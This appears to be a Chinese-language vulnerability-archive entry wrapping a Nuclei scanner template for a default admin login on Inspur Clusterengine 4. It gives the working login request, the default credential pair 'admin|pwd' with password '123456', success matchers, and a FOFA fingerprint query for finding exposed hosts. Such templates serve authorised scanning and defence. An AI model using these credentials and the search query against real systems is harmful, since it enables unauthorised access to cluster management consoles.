---
title: 'inspur-clusterengine-default-login: Inspur Clusterengine 4 - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: inspur
product: Inspur Clusterengine 4
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/inspur-clusterengine-default-login.yaml
biupoc_url: https://poc.biu.life/ti/2UCbIsvenzIMbCSc00NBMXkZhW2jx1Zl-jMD2zC6ELspAH_DahuyW5FrwGH2S238E3bloGRaAau1QQYQiCvy2TY_rq8PkHGwJjU20od975o4KieI
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/inspur-clusterengine-default-login.yaml
- https://s4e.io/tools/inspur-clusterengine-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=99894de098462956d4a70775bbf9f45ed9096c4d+69
- https://unit42.paloaltonetworks.com/network-attack-trends-february-april-2021/
- https://blog.csdn.net/qq_36197704/article/details/115665793
---

# inspur-clusterengine-default-login: Inspur Clusterengine 4 - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2UCbIsvenzIMbCSc00NBMXkZhW2jx1Zl-jMD2zC6ELspAH_DahuyW5FrwGH2S238E3bloGRaAau1QQYQiCvy2TY_rq8PkHGwJjU20od975o4KieI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Inspur Clusterengine 4
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Inspur Clusterengine version 4 default admin login credentials were successful.fofa: title="TSCEV4.0"

## PoC

```yaml
id: inspur-clusterengine-default-login

info:
  name: Inspur Clusterengine 4 - Default Admin Login
  author: ritikchaddha
  severity: high
  description: Inspur Clusterengine version 4 default admin login credentials were successful.
  reference:
    - https://blog.csdn.net/qq_36197704/article/details/115665793
  classification:
    cpe: cpe:2.3:a:inspur:clusterengine:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: inspur
    product: clusterengine
    fofa-query: title="TSCEV4.0"
  tags: default-login,inspur,clusterengine,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}

        op=login&username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin|pwd
      password:
        - 123456
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"exitcode":0'

      - type: word
        part: header
        words:
          - "username=admin|pwd"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220124c6d29161f0153012e4c51c0584e0bd8156905abcefb9a95936b961076badc02205676bd8fbfcc47946613beb0d4701d8251b7b6c9832830224142ce9709374232:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_inspur-clusterengine-default-login-inspur-clusterengine-4-default-admin-login.yaml`](../../pocs/2025/2025_inspur-clusterengine-default-login-inspur-clusterengine-4-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/inspur-clusterengine-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/inspur-clusterengine-default-login.yaml
- https://s4e.io/tools/inspur-clusterengine-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=99894de098462956d4a70775bbf9f45ed9096c4d+69
- https://unit42.paloaltonetworks.com/network-attack-trends-february-april-2021/
- https://blog.csdn.net/qq_36197704/article/details/115665793
